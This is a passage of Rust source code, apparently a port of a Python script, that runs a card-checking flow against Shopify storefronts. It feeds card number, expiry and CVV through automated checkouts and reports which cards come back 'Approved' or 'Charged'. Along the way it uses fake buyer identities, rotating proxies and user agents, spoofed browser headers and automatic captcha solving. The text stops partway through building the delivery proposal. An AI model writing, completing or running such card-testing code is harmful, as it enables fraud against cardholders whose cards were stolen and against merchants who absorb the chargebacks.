//! Core checkout validator: product selection, cart, checkout page, captcha,
//! shipping proposal, delivery proposal, card vault tokenization, submit and
//! receipt polling. Ported from `validate_card` in `ap.py`.

use crate::captcha::detect_and_solve_captcha;
use crate::gql::{MUTATION_SUBMIT, QUERY_POLL, QUERY_PROPOSAL_DELIVERY, QUERY_PROPOSAL_SHIPPING};
use crate::http::{build_client, build_headers, send_logged};
use crate::models::{KNOWN_CARD_RESPONSES, USER_AGENTS};
use crate::products::fetch_products;
use crate::state::AppState;
use crate::util::{
    amount_string, extract, extract_sst, format_python_time, netloc_of, normalize_response,
    parse_gql_errors, parse_proxy, pick_address, py_first_error_list_str, py_float_display, py_str,
    py_str_or_empty, py_truthy, random_identity, truncate_chars, value_to_f64,
};
use once_cell::sync::Lazy;
use rand::seq::SliceRandom;
use regex::Regex;
use reqwest::Method;
use serde_json::{json, Map, Value};
use std::time::{Duration, Instant};

static ATTEMPT_TOKEN_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"/checkouts/cn/([^/?#]+)").expect("valid attempt token regex"));
static PRICE_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(r#""price":\s*"([\d.]+)""#).expect("valid price regex"));
static COMMIT_SHA_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r#""commitSha"\s*:\s*"([a-f0-9]{40})""#).expect("valid commitSha regex")
});
static IDENT_SIG_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r#"checkoutCardsinkCallerIdentificationSignature":"([^"]+)""#)
        .expect("valid identification signature regex")
});

/// Result builder state mirroring the closure `_r` in `ap.py`.
pub struct ResultCtx {
    pub t0: Instant,
    pub cc: String,
    pub month: String,
    pub year: String,
    pub cvv: String,
    pub ourl: String,
    pub gateway: String,
    pub price: String,
    /// Python `chosen.get("title", "")`: missing -> "", explicit null -> null.
    pub product_title: Value,
}

fn product_title_from(entry: &Value) -> Value {
    entry
        .get("title")
        .cloned()
        .unwrap_or_else(|| Value::String(String::new()))
}

impl ResultCtx {
    pub fn new(cc: &str, month: &str, year: &str, cvv: &str, ourl: &str) -> Self {
        Self {
            t0: Instant::now(),
            cc: cc.to_string(),
            month: month.to_string(),
            year: year.to_string(),
            cvv: cvv.to_string(),
            ourl: ourl.to_string(),
            gateway: "UNKNOWN".to_string(),
            price: "0.00".to_string(),
            product_title: Value::String(String::new()),
        }
    }

    pub fn build(
        &self,
        response: &str,
        charged: &str,
        approved: &str,
        message: Option<&str>,
        is_site_error: Option<bool>,
        proxy_dead: bool,
    ) -> Value {
        let code_upper = response.to_uppercase();
        let site_error = match is_site_error {
            Some(v) => v,
            None => !KNOWN_CARD_RESPONSES.contains(&code_upper.as_str()),
        };
        let final_gateway = if !self.gateway.is_empty() && self.gateway != "UNKNOWN" {
            self.gateway.clone()
        } else {
            "Shopify Payments".to_string()
        };
        let proxy_status = if proxy_dead { "Dead" } else { "Live" };
        let message_eff = match message {
            Some(m) if !m.is_empty() => m.to_string(),
            _ => response.to_string(),
        };
        let elapsed = self.t0.elapsed().as_secs_f64();
        json!({
            "Response": response,
            "Message": message_eff,
            "code": response,
            "decline_code": response,
            "Gateway": final_gateway,
            "Price": self.price,
            "Proxy": proxy_status,
            "Status": !site_error,
            "Gate": final_gateway,
            "CC": format!("{}|{}|{}|{}", self.cc, self.month, self.year, self.cvv),
            "Product": &self.product_title,
            "Site": self.ourl,
            "Charged": charged,
            "Approved": approved,
            "Time": format_python_time(elapsed),
            "Retry": site_error,
        })
    }
}

fn set_header(headers: &mut Vec<(String, String)>, key: &str, value: &str) {
    if let Some(pos) = headers
        .iter()
        .position(|(k, _)| k.eq_ignore_ascii_case(key))
    {
        headers[pos].1 = value.to_string();
    } else {
        headers.push((key.to_string(), value.to_string()));
    }
}

fn set_pointer(root: &mut Value, pointer: &str, value: Value) {
    if let Some(slot) = root.pointer_mut(pointer) {
        *slot = value;
    }
}

fn get_str(v: Option<&Value>, key: &str) -> String {
    match v.and_then(|x| x.get(key)) {
        Some(Value::String(s)) => s.clone(),
        Some(Value::Null) | None => String::new(),
        Some(other) => py_str(other),
    }
}

fn get_obj(v: Option<&Value>) -> Option<&Map<String, Value>> {
    v.and_then(|x| x.as_object())
}

/// Python pattern: `d.get("value", {}).get("amount") or d.get("amount")`.
fn nested_amount(v: Option<&Value>) -> Option<String> {
    let value_amt = v.and_then(|x| x.get("value")).and_then(|x| x.get("amount"));
    if let Some(a) = value_amt {
        if py_truthy(a) {
            return amount_string(a);
        }
    }
    let direct = v.and_then(|x| x.get("amount"));
    if let Some(a) = direct {
        if py_truthy(a) {
            return amount_string(a);
        }
    }
    None
}

/// Approved flag for receipt failure/rejection verdicts (includes EXPIRED_CARD).
fn approved_for_card_norm(norm: &str) -> &'static str {
    if matches!(
        norm,
        "INSUFFICIENT_FUNDS" | "INVALID_CVC" | "3DS_REQUIRED" | "EXPIRED_CARD"
    ) {
        "True"
    } else {
        "False"
    }
}

fn site_error_for_exception(ctx: &ResultCtx, err_str: &str) -> Value {
    let lower = err_str.to_lowercase();
    let is_proxy = [
        "proxy",
        "tunnel",
        "407",
        "could not connect to proxy",
        "connection to proxy",
    ]
    .iter()
    .any(|k| lower.contains(k));
    if is_proxy {
        ctx.build(
            "PROXY_ERROR",
            "False",
            "False",
            Some(err_str),
            Some(true),
            true,
        )
    } else {
        ctx.build(
            "SITE_ERROR",
            "False",
            "False",
            Some(err_str),
            Some(true),
            false,
        )
    }
}

/// Core validator. Mirrors `validate_card` from `ap.py`.
#[allow(clippy::too_many_arguments)]
pub async fn validate_card(
    state: &AppState,
    cc: &str,
    month: &str,
    year: &str,
    cvv: &str,
    site_url: &str,
    variant_id: Option<&str>,
    proxy_str: Option<&str>,
    max_price: Option<f64>,
) -> Value {
    let cfg = &state.config;
    let effective_max_price = max_price.unwrap_or(cfg.max_price);

    let site_url = site_url.trim();
    let ourl = if site_url.starts_with("http") {
        site_url.to_string()
    } else {
        format!("https://{}", site_url)
    };
    let hostname = netloc_of(&ourl);
    let mut ctx = ResultCtx::new(cc, month, year, cvv, &ourl);
    let ua = USER_AGENTS
        .choose(&mut rand::thread_rng())
        .copied()
        .unwrap_or(USER_AGENTS[0])
        .to_string();

    let proxy_url = parse_proxy(proxy_str);
    let logger = &state.logger;
    let client = match build_client(cfg, proxy_url.as_deref(), true) {
        Ok(c) => c,
        Err(e) => {
            let err_str = format!("ClientBuildError: {}", truncate_chars(&e, 100));
            return site_error_for_exception(&ctx, &err_str);
        }
    };

    let sem = state.site_semaphore(&hostname);
    let _permit = match sem.acquire().await {
        Ok(p) => p,
        Err(_) => {
            return ctx.build(
                "SITE_ERROR",
                "False",
                "False",
                Some("Semaphore closed"),
                Some(true),
                false,
            )
        }
    };

    // ── 0. Fetch product ─────────────────────────────────────────────────
    let (first, last, email) = random_identity();

    let (best, all_candidates, err) = fetch_products(state, &ourl, proxy_str).await;

    let mut variant_id_owned: Option<String> =
        variant_id.filter(|s| !s.is_empty()).map(|s| s.to_string());

    let price_of = |v: &Value| -> f64 {
        match v.get("price") {
            Some(Value::String(s)) => s.parse::<f64>().unwrap_or(999999.0),
            Some(other) => value_to_f64(other).unwrap_or(999999.0),
            None => 999999.0,
        }
    };

    let candidates_under_max: Vec<Value> = if !all_candidates.is_empty() {
        all_candidates
            .iter()
            .filter(|c| price_of(c) <= effective_max_price)
            .cloned()
            .collect()
    } else {
        match &best {
            Some(b) if price_of(b) <= effective_max_price => vec![b.clone()],
            _ => Vec::new(),
        }
    };

    if variant_id_owned.is_none() {
        if candidates_under_max.is_empty() {
            let msg = err
                .filter(|e| !e.is_empty())
                .unwrap_or_else(|| format!("No products under ${:.2}", effective_max_price));
            return ctx.build(
                "NO_PRODUCT",
                "False",
                "False",
                Some(&msg),
                Some(true),
                false,
            );
        }
        let chosen = match candidates_under_max.choose(&mut rand::thread_rng()) {
            Some(c) => c.clone(),
            None => {
                return ctx.build(
                    "NO_PRODUCT",
                    "False",
                    "False",
                    Some(&format!("No products under ${:.2}", effective_max_price)),
                    Some(true),
                    false,
                )
            }
        };
        let vid = chosen.get("variant_id").map(py_str).unwrap_or_default();
        variant_id_owned = Some(vid);
        ctx.price = chosen
            .get("price")
            .map(py_str)
            .unwrap_or_else(|| "0.00".to_string());
        ctx.product_title = product_title_from(&chosen);
    } else {
        let wanted = variant_id_owned.clone().unwrap_or_default();
        let matched = all_candidates
            .iter()
            .find(|c| c.get("variant_id").map(py_str).as_deref() == Some(wanted.as_str()))
            .cloned();
        match matched {
            Some(m) => {
                ctx.price = m
                    .get("price")
                    .map(py_str)
                    .unwrap_or_else(|| "0.00".to_string());
                ctx.product_title = product_title_from(&m);
            }
            None => {
                return ctx.build(
                    "SKIPPED_PRICE_TOO_HIGH",
                    "False",
                    "False",
                    Some("Variant not found"),
                    Some(true),
                    false,
                )
            }
        }
    }
    let variant_id = variant_id_owned.unwrap_or_default();

    if let Ok(price_f) = ctx.price.parse::<f64>() {
        if price_f > effective_max_price {
            let msg = format!("${} > ${:.2}", ctx.price, effective_max_price);
            return ctx.build(
                "SKIPPED_PRICE_TOO_HIGH",
                "False",
                "False",
                Some(&msg),
                Some(true),
                false,
            );
        }
    }

    let base_headers: Vec<(String, String)> = vec![
        ("User-Agent".to_string(), ua.clone()),
        (
            "Accept".to_string(),
            "application/json, text/plain, */*".to_string(),
        ),
        ("Accept-Language".to_string(), "en-US,en;q=0.9".to_string()),
        ("Content-Type".to_string(), "application/json".to_string()),
        ("Origin".to_string(), ourl.clone()),
        ("Referer".to_string(), format!("{}/", ourl)),
        (
            "sec-ch-ua".to_string(),
            "\"Chromium\";v=\"136\", \"Not_A.Brand\";v=\"24\"".to_string(),
        ),
        ("sec-ch-ua-mobile".to_string(), "?0".to_string()),
        ("sec-ch-ua-platform".to_string(), "\"Windows\"".to_string()),
    ];

    // ── 1. Add to cart ──────────────────────────────────────────────────
    let variant_id_int: i64 = match variant_id.parse::<i64>() {
        Ok(v) => v,
        Err(_) => {
            let msg = format!(
                "ValueError: invalid literal for int() with base 10: '{}'",
                truncate_chars(&variant_id, 100)
            );
            return ctx.build(
                "SITE_ERROR",
                "False",
                "False",
                Some(&msg),
                Some(true),
                false,
            );
        }
    };
    let cart_url = format!("{}/cart/add.js", ourl);
    let form_body = format!("id={}&quantity=1", variant_id).into_bytes();
    let cart_json_body = json!({"items": [{"id": variant_id_int, "quantity": 1}]});
    let mut cart_added = false;
    for attempt in 0..2 {
        let content_type = if attempt == 0 {
            "application/x-www-form-urlencoded"
        } else {
            "application/json"
        };
        let mut hdrs = base_headers.clone();
        set_header(&mut hdrs, "Content-Type", content_type);
        set_header(&mut hdrs, "Accept", "application/json");
        let result = if attempt == 0 {
            send_logged(
                logger,
                &client,
                Method::POST,
                &cart_url,
                build_headers(&hdrs),
                None,
                None,
                Some(form_body.clone()),
                "",
            )
            .await
        } else {
            send_logged(
                logger,
                &client,
                Method::POST,
                &cart_url,
                build_headers(&hdrs),
                None,
                Some(&cart_json_body),
                None,
                "",
            )
            .await
        };
        match result {
            Ok(r) => {
                if r.status == 200 {
                    cart_added = true;
                    break;
                }
            }
            Err(_) => continue,
        }
    }
    if !cart_added {
        return ctx.build(
            "CART_FAILED",
            "False",
            "False",
            Some("Could not add to cart"),
            Some(true),
            false,
        );
    }

    // ── 2. Get checkout page ────────────────────────────────────────────
    let mut checkout_headers = base_headers.clone();
    set_header(
        &mut checkout_headers,
        "Accept",
        "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    );
    let checkout_post_url = format!("{}/checkout/", ourl);
    let (mut checkout_url, mut page_text, checkout_resp_headers) = match send_logged(
        logger,
        &client,
        Method::POST,
        &checkout_post_url,
        build_headers(&checkout_headers),
        None,
        None,
        None,
        "",
    )
    .await
    {
        Ok(cr) => (cr.url.clone(), cr.text.clone(), cr.headers.clone()),
        Err(_) => {
            return ctx.build(
                "TIMEOUT",
                "False",
                "False",
                Some("Checkout timed out"),
                Some(true),
                false,
            )
        }
    };

    // ── 2b. Captcha detection & solve ───────────────────────────────────
    let page_lower = page_text.to_lowercase();
    let has_captcha = [
        "hcaptcha",
        "recaptcha",
        "turnstile",
        "cf-challenge",
        "challenge-platform",
    ]
    .iter()
    .any(|ind| page_lower.contains(ind));
    if has_captcha {
        eprintln!("[WARN] shopify: [CAPTCHA] Detected on checkout page — solving...");
        let captcha_token = detect_and_solve_captcha(
            &checkout_url,
            &page_text,
            true,
            &cfg.captcha_api_key,
            &cfg.captcha_api_base,
        )
        .await;
        if let Some(token) = captcha_token {
            eprintln!("[WARN] shopify: [CAPTCHA] Solved! Retrying with token...");
            let mut retry_headers = base_headers.clone();
            set_header(
                &mut retry_headers,
                "Accept",
                "text/html,application/xhtml+xml,*/*;q=0.8",
            );
            set_header(&mut retry_headers, "x-captcha-token", &token);
            set_header(&mut retry_headers, "x-turnstile-token", &token);
            set_header(&mut retry_headers, "x-hcaptcha-token", &token);
            if let Ok(cr2) = send_logged(
                logger,
                &client,
                Method::GET,
                &checkout_url,
                build_headers(&retry_headers),
                None,
                None,
                None,
                "",
            )
            .await
            {
                let new_len = cr2.text.chars().count() as f64;
                let old_len = page_text.chars().count() as f64;
                if cr2.status == 200 && new_len > old_len * 0.5 {
                    page_text = cr2.text.clone();
                    checkout_url = cr2.url.clone();
                }
            }
        } else {
            eprintln!("[WARN] shopify: [CAPTCHA] Solve failed — continuing anyway");
        }
    }

    let lower_url = checkout_url.to_lowercase();
    if lower_url.contains("login")
        || lower_url.contains("/account")
        || lower_url.contains("password")
    {
        return ctx.build(
            "SITE_REQUIRES_LOGIN",
            "False",
            "False",
            Some("Store requires login"),
            Some(true),
            false,
        );
    }

    let attempt_token: String = if let Some(caps) = ATTEMPT_TOKEN_RE.captures(&checkout_url) {
        caps.get(1)
            .map(|m| m.as_str().to_string())
            .unwrap_or_default()
    } else {
        checkout_url
            .trim_end_matches('/')
            .rsplit('/')
            .next()
            .unwrap_or("")
            .split('?')
            .next()
            .unwrap_or("")
            .to_string()
    };
    if attempt_token.is_empty() || attempt_token.chars().count() < 4 {
        return ctx.build(
            "NO_ATTEMPT_TOKEN",
            "False",
            "False",
            Some("No attempt token in URL"),
            Some(true),
            false,
        );
    }

    let mut sst = match extract_sst(&page_text, &checkout_resp_headers) {
        Some(v) => v,
        None => {
            return ctx.build(
                "NO_SESSION_TOKEN",
                "False",
                "False",
                Some("No session token in HTML"),
                Some(true),
                false,
            )
        }
    };

    let queue_token = extract(&page_text, "queueToken&quot;:&quot;", "&quot;")
        .or_else(|| extract(&page_text, "\"queueToken\":\"", "\""))
        .unwrap_or_default();
    let stable_id = extract(&page_text, "stableId&quot;:&quot;", "&quot;")
        .or_else(|| extract(&page_text, "\"stableId\":\"", "\""))
        .unwrap_or_else(|| "1".to_string());
    let merch_gid = extract(&page_text, "ProductVariantMerchandise/", "&quot;")
        .or_else(|| extract(&page_text, "ProductVariantMerchandise/", "&q"))
        .or_else(|| {
            extract(
                &page_text,
                "\"merchandiseId\":\"gid://shopify/ProductVariantMerchandise/",
                "\"",
            )
        })
        .unwrap_or_else(|| variant_id.clone());

    let mut currency = "USD".to_string();
    for (s, e) in [
        ("currencyCode&quot;:&quot;", "&quot;"),
        ("\"currencyCode\":\"", "\""),
    ] {
        if let Some(val) = extract(&page_text, s, e) {
            if val.chars().count() == 3 && val.chars().all(|c| c.is_alphabetic()) {
                currency = val.to_uppercase();
                break;
            }
        }
    }

    let addr = pick_address(&ourl, Some(&currency));
    let country_code = addr.country_code.to_string();
    let phone = addr.phone.to_string();
    let street = addr.address1.to_string();
    let city = addr.city.to_string();
    let state_code = addr.zone_code.to_string();
    let s_zip = addr.postal_code.to_string();

    let subtotal = extract(
        &page_text,
        "subtotalBeforeTaxesAndShipping&quot;:{&quot;value&quot;:{&quot;amount&quot;:&quot;",
        "&quot;",
    )
    .or_else(|| {
        extract(
            &page_text,
            "\"subtotalBeforeTaxesAndShipping\":{\"value\":{\"amount\":\"",
            "\"",
        )
    })
    .or_else(|| {
        PRICE_RE
            .captures(&page_text)
            .and_then(|c| c.get(1))
            .map(|m| m.as_str().to_string())
    })
    .unwrap_or_else(|| "0.01".to_string());

    let unescaped = page_text.replace("&quot;", "\"").replace("&amp;", "&");
    let build_id = COMMIT_SHA_RE
        .captures(&unescaped)
        .and_then(|c| c.get(1))
        .map(|m| m.as_str().to_string());

    let source_token = extract(
        &page_text,
        "name=\"serialized-sourceToken\" content=\"",
        "\"",
    )
    .map(|v| v.replace("&quot;", "").trim_matches('"').to_string());

    let ident_sig = IDENT_SIG_RE
        .captures(&unescaped)
        .and_then(|c| c.get(1))
        .map(|m| m.as_str().to_string());

    let graphql_url = format!("https://{}/checkouts/unstable/graphql", hostname);

    let mut gql_headers = base_headers.clone();
    set_header(
        &mut gql_headers,
        "shopify-checkout-client",
        "checkout-web/1.0",
    );
    set_header(
        &mut gql_headers,
        "shopify-checkout-source",
        &format!("id=\"{}\", type=\"cn\"", attempt_token),
    );
    set_header(&mut gql_headers, "x-checkout-one-session-token", &sst);
    set_header(&mut gql_headers, "sec-fetch-dest", "empty");
    set_header(&mut gql_headers, "sec-fetch-mode", "cors");
    set_header(&mut gql_headers, "sec-fetch-site", "same-origin");
    if let Some(bid) = build_id.as_deref() {
        if !bid.is_empty() {
            set_header(&mut gql_headers, "x-checkout-web-build-id", bid);
            set_header(
                &mut gql_headers,
                "x-checkout-web-deploy-stage",
                "production",
            );
        }
    }
    if let Some(st) = source_token.as_deref() {
        if !st.is_empty() {
            set_header(&mut gql_headers, "x-checkout-web-source-id", st);
        }
    }

    let merch_id_full = format!("gid://shopify/ProductVariantMerchandise/{}", merch_gid);
    let variant_id_full = format!("gid://shopify/ProductVariant/{}", variant_id);

    let ship_vars = json!({
        "sessionInput": {"sessionToken": &sst},
        "queueToken": &queue_token,
        "discounts": {"lines": [], "acceptUnexpectedDiscounts": true},
        "delivery": {
            "deliveryLines": [{
                "destination": {
                    "partialStreetAddress": {
                        "address1": &street, "address2": "", "city": &city,
                        "countryCode": &country_code, "postalCode": &s_zip,
                        "firstName": &first, "lastName": &last,
                        "zoneCode": &state_code, "phone": &phone
                    }
                },
                "selectedDeliveryStrategy": {
                    "deliveryStrategyMatchingConditions": {
                        "estimatedTimeInTransit": {"any": true},
                        "shipments": {"any": true}
                    },
                    "options": {}
                },
                "targetMerchandiseLines": {"any": true},
                "deliveryMethodTypes": ["SHIPPING"],
                "expectedTotalPrice": {"any": true},
                "destinationChanged": true
            }],
            "noDeliveryRequired": [],
            "useProgressiveRates": false,
            "prefetchShippingRatesStrategy": null,
            "supportsSplitShipping": true
        },
        "merchandise": {
            "merchandiseLines": [{
                "stableId": &stable_id,
                "merchandise": {
                    "productVariantReference": {
                        "id": &merch_id_full,
                        "variantId": &variant_id_full,
                        "properties": [],
                        "sellingPlanId": null,
                        "sellingPlanDigest": null
                    }
                },
                "quantity": {"items": {"value": 1}},
                "expectedTotalPrice": {"value": {"amount": &subtotal, "currencyCode": &currency}},
                "lineComponentsSource": null,
                "lineComponents": []
            }]
        },
        "payment": {
            "totalAmount": {"any": true},
            "paymentLines": [],
            "billingAddress": {
                "streetAddress": {
                    "address1": "", "city": "", "countryCode": &country_code,
                    "lastName": "", "zoneCode": &state_code, "phone": ""
                }
            }
        },
        "buyerIdentity": {
            "customer": {"presentmentCurrency": &currency, "countryCode": &country_code},
            "email": &email,
            "emailChanged": false,
            "phoneCountryCode": &country_code,
            "marketingConsent": [{"email": {"value": &email}}],
            "shopPayOptInPhone": {"countryCode": &country_code},
            "rememberMe": false
        },
        "tip": {"tipLines": []},
        "taxes": {
            "proposedAllocations": null,
            "proposedTotalAmount": {"value": {"amount": "0", "currencyCode": &currency}},
            "proposedTotalIncludedAmount": null,
            "proposedMixedStateTotalAmount": null,
            "proposedExemptions": []
        },
        "note": {"message": null, "customAttributes": []},
        "localizationExtension": {"fields": []},
        "nonNegotiableTerms": null,
        "scriptFingerprint": {
            "signature": null, "signatureUuid": null,
            "lineItemScriptChanges": [], "paymentScriptChanges": [],
            "shippingScriptChanges": []
        },
        "optionalDuties": {"buyerRefusesDuties": false},
        "deliveryExpectations": {"deliveryExpectationLines": []},
        "memberships": {"memberships": []},
        "cartMetafields": []
    });

    // ── 3. Shipping proposal ────────────────────────────────────────────
    let mut resp_json: Option<Value> = None;
    let mut last_ship_sst: Option<String> = None;
    for attempt in 0..3 {
        let payload = json!({
            "query": QUERY_PROPOSAL_SHIPPING.as_str(),
            "variables": &ship_vars,
            "operationName": "Proposal",
        });
        let r = match send_logged(
            logger,
            &client,
            Method::POST,
            &graphql_url,
            build_headers(&gql_headers),
            Some(&[("operationName", "Proposal")]),
            Some(&payload),
            None,
            "",
        )
        .await
        {
            Ok(r) => r,
            Err(_) => {
                if attempt < 2 {
                    tokio::time::sleep(Duration::from_secs(1)).await;
                }
                continue;
            }
        };
        // Only the final response's header is used (ap.py reads r.headers
        // after the retry loop), so reset when a later response omits it.
        last_ship_sst = r.headers.get("x-checkout-one-session-token").cloned();
        match r.json() {
            Ok(v) => {
                if v.is_object() {
                    resp_json = Some(v);
                }
            }
            Err(_) => {
                if attempt < 2 {
                    tokio::time::sleep(Duration::from_secs(1)).await;
                }
                continue;
            }
        }
        let rj = match resp_json.as_ref() {
            Some(v) => v,
            None => continue,
        };
        let has_session = rj
            .get("data")
            .filter(|d| py_truthy(d))
            .and_then(|d| d.get("session"))
            .map(py_truthy)
            .unwrap_or(false);
        if has_session {
            break;
        }
        let gql_errs: Vec<Value> = rj
            .get("errors")
            .and_then(|e| e.as_array())
            .cloned()
            .unwrap_or_default();
        if !gql_errs.is_empty() {
            eprintln!(
                "[DEBUG] shopify: shipping proposal GQL errors: {}",
                py_first_error_list_str(&gql_errs)
            );
            let interpreted = parse_gql_errors(&gql_errs);
            let msg = truncate_chars(&py_first_error_list_str(&gql_errs), 120);
            if matches!(
                interpreted.as_str(),
                "SESSION_EXPIRED" | "SITE_REQUIRES_LOGIN" | "THROTTLED" | "NO_PRODUCT"
            ) {
                return ctx.build(
                    &interpreted,
                    "False",
                    "False",
                    Some(&msg),
                    Some(true),
                    false,
                );
            }
            if attempt < 2 {
                tokio::time::sleep(Duration::from_millis(1500)).await;
                continue;
            }
            return ctx.build(
                &interpreted,
                "False",
                "False",
                Some(&msg),
                Some(true),
                false,
            );
        }
    }

    let has_session_final = resp_json
        .as_ref()
        .and_then(|v| v.get("data"))
        .and_then(|d| d.get("session"))
        .map(py_truthy)
        .unwrap_or(false);
    if !has_session_final {
        return ctx.build(
            "GRAPHQL_ERROR",
            "False",
            "False",
            Some("No session in shipping response"),
            Some(true),
            false,
        );
    }

    if let Some(h) = last_ship_sst {
        if !h.is_empty() {
            sst = h;
            set_header(&mut gql_headers, "x-checkout-one-session-token", &sst);
        }
    }

    let session_data = resp_json
        .as_ref()
        .and_then(|v| v.get("data"))
        .and_then(|d| d.get("session"));
    let negotiate = session_data.and_then(|s| s.get("negotiate"));

    let neg_errors: Vec<Value> = negotiate
        .and_then(|n| n.get("errors"))
        .and_then(|e| e.as_array())
        .cloned()
        .unwrap_or_default();
    if !neg_errors.is_empty() {
        let code = parse_gql_errors(&neg_errors);
        if code != "GRAPHQL_ERROR" {
            let msg = truncate_chars(&py_first_error_list_str(&neg_errors), 120);
            return ctx.build(&code, "False", "False", Some(&msg), Some(true), false);
        }
    }

    let result_obj: &Value = negotiate
        .and_then(|n| n.get("result"))
        .unwrap_or(&Value::Null);
    let result_type = get_str(Some(result_obj), "__typename");
    if result_type == "CheckpointDenied" {
        return ctx.build(
            "CHECKPOINTDENIED",
            "False",
            "False",
            Some("Checkpoint denied"),
            Some(true),
            false,
        );
    }
    if result_type == "Throttled" || result_type == "TooManyRequests" {
        return ctx.build(
            "THROTTLED",
            "False",
            "False",
            Some("Rate limited"),
            Some(true),
            false,
        );
    }
    if result_type == "NegotiationResultFailed" {
        return ctx.build(
            "NEGOTIATE_FAILED",
            "False",
            "False",
            Some("Negotiation failed"),
            Some(true),
            false,
        );
    }

    let checkpoint_data: Option<Value> = result_obj.get("checkpointData").cloned();
    let seller: Option<&Map<String, Value>> =
        get_obj(result_obj.get("sellerProposal")).filter(|m| !m.is_empty());
    let seller = match seller {
        Some(s) => s,
        None => {
            return ctx.build(
                "NO_SELLER_PROPOSAL",
                "False",
                "False",
                Some("No seller proposal"),
                Some(true),
                false,
            )
        }
    };
    let seller_val = Value::Object(seller.clone());

    let running_total_data = seller_val.get("runningTotal").filter(|v| py_truthy(v));
    let mut running_total = nested_amount(running_total_data).unwrap_or_else(|| "0".to_string());

    let delivery_data = seller_val.get("delivery").filter(|v| py_truthy(v));
    let mut delivery_strategy = String::new();
    let mut shipping_amount = 0.0f64;
    if get_str(delivery_data, "__typename") == "FilledDeliveryTerms" {
        if let Some(line0) = delivery_data
            .and_then(|d| d.get("deliveryLines"))
            .and_then(|v| v.as_array())
            .and_then(|a| a.first())
        {
            if let Some(st0) = line0
                .get("availableDeliveryStrategies")
                .and_then(|v| v.as_array())
                .and_then(|a| a.first())
            {
                delivery_strategy = get_str(Some(st0), "handle");
                let amt_data = st0.get("amount").filter(|v| py_truthy(v));
                shipping_amount = nested_amount(amt_data)
                    .and_then(|s| s.parse::<f64>().ok())
                    .unwrap_or(0.0);
            }
        }
    }

    let tax_data = seller_val.get("tax").filter(|v| py_truthy(v));
    let mut tax_amount = 0.0f64;
    if get_str(tax_data, "__typename") == "FilledTaxTerms" {
        let tax_amt_data = tax_data
            .and_then(|t| t.get("totalTaxAmount"))
            .filter(|v| py_truthy(v));
        if let Some(val) = nested_amount(tax_amt_data) {
            if let Ok(f) = val.parse::<f64>() {
                tax_amount = f;
            }
        }
    }

    let payment_data = seller_val.get("payment").filter(|v| py_truthy(v));
    let mut payment_identifier: Option<String> = None;
    if get_str(payment_data, "__typename") == "FilledPaymentTerms" {
        if let Some(lines) = payment_data
            .and_then(|p| p.get("availablePaymentLines"))
            .and_then(|v| v.as_array())
        {
            for line in lines {
                let pm = line.get("paymentMethod").filter(|v| py_truthy(v));
                let pid = pm
                    .and_then(|p| p.get("paymentMethodIdentifier"))
                    .filter(|v| py_truthy(v));
                if let Some(pid_val) = pid {
                    let detected_gateway =
                        ["extensibilityDisplayName", "name", "brand", "displayName"]
                            .iter()
                            .find_map(|k| {
                                pm.and_then(|p| p.get(*k))
                                    .filter(|v| py_truthy(v))
                                    .map(py_str)
                            })
                            .unwrap_or_else(|| "Shopify Payments".to_string());
                    let lower_gw = detected_gateway.to_lowercase();
                    if lower_gw.contains("shopify") && lower_gw.contains("payments") {
                        payment_identifier = Some(py_str(pid_val));
                        ctx.gateway = detected_gateway;
                        let rt_f = match running_total.parse::<f64>() {
                            Ok(v) => v,
                            Err(_) => {
                                let msg = format!(
                                    "ValueError: could not convert string to float: '{}'",
                                    truncate_chars(&running_total, 100)
                                );
                                return ctx.build(
                                    "SITE_ERROR",
                                    "False",
                                    "False",
                                    Some(&msg),
                                    Some(true),
                                    false,
                                );
                            }
                        };
                        ctx.price = format!("{:.2}", rt_f + shipping_amount + tax_amount);
                        if let Ok(pf) = ctx.price.parse::<f64>() {
                            if pf > cfg.max_price {
                                let msg = format!("Total ${} > ${:.2}", ctx.price, cfg.max_price);
                                return ctx.build(
                                    "SKIPPED_PRICE_TOO_HIGH",
                                    "False",
                                    "False",
                                    Some(&msg),
                                    Some(true),
                                    false,
                                );
                            }
                        }
                        break;
                    }
                }
            }
        }
    }
    let payment_identifier = match payment_identifier {
        Some(p) => p,
        None => {
            return ctx.build(
                "NO_SHOPIFY_PAYMENTS_GATEWAY",
                "False",
                "False",
                Some("Store does not use Shopify Payments"),
                Some(true),
                false,
            )
        }
    };

    // ── 4. Delivery proposal ────────────────────────────────────────────
    let mut deliv_vars = ship_vars.clone();
    set_pointer(&mut deliv_vars, "/sessionInput/sessionToken", json!(&sst));
    let street_address = json!({
        "streetAddress": {
            "address1": &street, "address2": "", "city": &city,
            "countryCode": &country_code, "postalCode": &s_zip,
            "firstName": &first, "lastName": &last,
            "zoneCode": &state_code, "phone": &phone
        }
    });
    set_pointer(
        &mut deliv_vars,
        "/delivery/deliveryLines/0/destination",
        street_address.clone(),
    );
    set_pointer(
        &mut deliv_vars,
        "/delivery/deliveryLines/0/selectedDeliveryStrategy",
        json!({
            "deliveryStrategyByHandle": {
                "handle": &delivery_strategy,
                "customDeliveryRate": false
            },
            "options": {}
        }),
    );
    set_pointer(
        &mut deliv_vars,
        "/delivery/deliveryLines/0/targetMerchandiseLines",
        json!({"lines": [{"stableId": &stable_id}]}),
    );
    set_pointer(
        &mut deliv_vars,
        "/delivery/deliveryLines/0/expectedTotalPrice",
        json!({"value": {
            "amount": py_float_display(shipping_amount),
            "currencyCode": &currency
        }}),
    );
    set_pointer(
        &mut deliv_vars,
        "/delivery/deliveryLines/0/destinationChanged",
        json!(false),
    );
    set_pointer(
        &mut deliv_vars,
        "/payment/billingAddress",
        street_address.clone(),
    );
    set_pointer(
        &mut deliv_vars,
        "/taxes/proposedTotalAmount",
        json!({"value": {
            "amount": py_float_display(tax_amount),
            "currencyCode": &currency
        }}),
    );
    set_pointer(
        &mut deliv_vars,
        "/buyerIdentity/shopPayOptInPhone",
        json!({"number": &phone, "countryCode": &country_code}),
    );
    if crate::util::opt_truthy(checkpoint_data.as_ref()) {
        // checkpointData is a new top-level key (not present in ship_vars),
        // so insert it directly rather than via JSON pointer replacement.
        if let Some(obj) = deliv_vars.as_object_mut() {
            obj.insert(
                "checkpointData".to_string(),
                checkpoint_data.clone().unwrap_or(Value::Null),
            );
        }
    }

    let deliv_payload = json!({
        "query": QUERY_PROPOSAL_DELIVERY.as_str(),
        "variables": &deliv_vars,
        "operationName": "Proposal",
    });
